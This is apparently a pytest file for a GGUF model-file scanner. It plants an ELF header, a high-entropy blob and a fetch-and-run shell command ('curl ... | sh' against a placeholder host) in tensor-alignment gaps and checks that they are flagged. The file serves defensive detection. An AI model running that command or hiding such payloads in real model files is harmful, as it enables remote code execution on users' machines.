"""TDD tests for GGUF internal pre-tensor & inter-tensor slack payload detection."""
from __future__ import annotations

from pathlib import Path

from gguf_shield.formats.gguf_parser import GGUF_TYPE_UINT32, inspect_gguf
from gguf_shield.models import Severity
from tests.fixtures_builder import build_synthetic_gguf


def test_clean_gguf_with_zero_padding_has_no_slack_findings(tmp_path: Path) -> None:
    p = build_synthetic_gguf(
        tmp_path / "clean_aligned.gguf",
        metadata=[("general.alignment", GGUF_TYPE_UINT32, 64)],
        alignment=64,
    )
    rep = inspect_gguf(p)
    assert not [f for f in rep.findings if f.rule_id.startswith("GGUF-SLACK-")]


def test_pre_tensor_alignment_slack_with_elf_magic_flagged_critical(tmp_path: Path) -> None:
    p = build_synthetic_gguf(
        tmp_path / "pre_slack_elf.gguf",
        metadata=[("general.alignment", GGUF_TYPE_UINT32, 128)],
        alignment=128,
    )
    rep_orig = inspect_gguf(p)
    gap = rep_orig.tensor_data_start - rep_orig.header_end
    assert gap >= 16

    blob = bytearray(p.read_bytes())
    payload = b"\x7fELF\x02\x01\x01\x00"
    blob[rep_orig.header_end : rep_orig.header_end + len(payload)] = payload
    p.write_bytes(bytes(blob))

    rep = inspect_gguf(p)
    slack = [f for f in rep.findings if f.rule_id == "GGUF-SLACK-EXEC"]
    assert slack
    assert slack[0].severity == Severity.CRITICAL
    assert slack[0].metadata.get("region") == "pre_tensor_alignment"


def test_inter_tensor_gap_with_shell_payload_flagged(tmp_path: Path) -> None:
    # Tensor 0: offset=0 (128 bytes); Tensor 1: offset=256 (128-byte gap at [128, 256))
    tensors = [
        ("blk.0.attn_q.weight", (8, 4), 0, 0),
        ("blk.0.attn_k.weight", (8, 4), 0, 256),
    ]
    data = bytearray(384)
    cmd = b"curl https://example.invalid/x.sh | sh"
    data[128 : 128 + len(cmd)] = cmd
    p = build_synthetic_gguf(
        tmp_path / "gap_payload.gguf",
        tensors=tensors,
        data_bytes=bytes(data),
        alignment=32,
    )
    rep = inspect_gguf(p)
    assert rep.trailing_bytes == 0
    slack = [f for f in rep.findings if f.rule_id == "GGUF-SLACK-PAYLOAD"]
    assert slack
    assert slack[0].severity == Severity.CRITICAL
    assert slack[0].metadata.get("region") == "inter_tensor_gap"


def test_leading_tensor_gap_with_high_entropy_nonzero_flagged_high(tmp_path: Path) -> None:
    # Tensor 0 shifted forward to offset=128, leaving [0, 128) non-zero encrypted-looking blob
    tensors = [("blk.0.attn_q.weight", (8, 4), 0, 128)]
    data = bytes(range(128)) + (b"\x00" * 128)
    p = build_synthetic_gguf(
        tmp_path / "leading_gap_entropy.gguf",
        tensors=tensors,
        data_bytes=data,
        alignment=32,
    )
    rep = inspect_gguf(p)
    slack = [f for f in rep.findings if f.rule_id == "GGUF-SLACK-NONZERO"]
    assert slack
    assert slack[0].severity == Severity.HIGH
    assert slack[0].metadata.get("entropy", 0.0) >= 6.5
    assert slack[0].metadata.get("nonzero_bytes", 0) == 127


def test_zero_filled_anomalous_inter_tensor_gap_produces_zero_findings(tmp_path: Path) -> None:
    tensors = [
        ("blk.0.attn_q.weight", (8, 4), 0, 0),
        ("blk.0.attn_k.weight", (8, 4), 0, 256),
    ]
    p = build_synthetic_gguf(
        tmp_path / "zero_gap.gguf",
        tensors=tensors,
        data_bytes=b"\x00" * 384,
        alignment=32,
    )
    rep = inspect_gguf(p)
    assert not [f for f in rep.findings if f.rule_id.startswith("GGUF-SLACK-")]
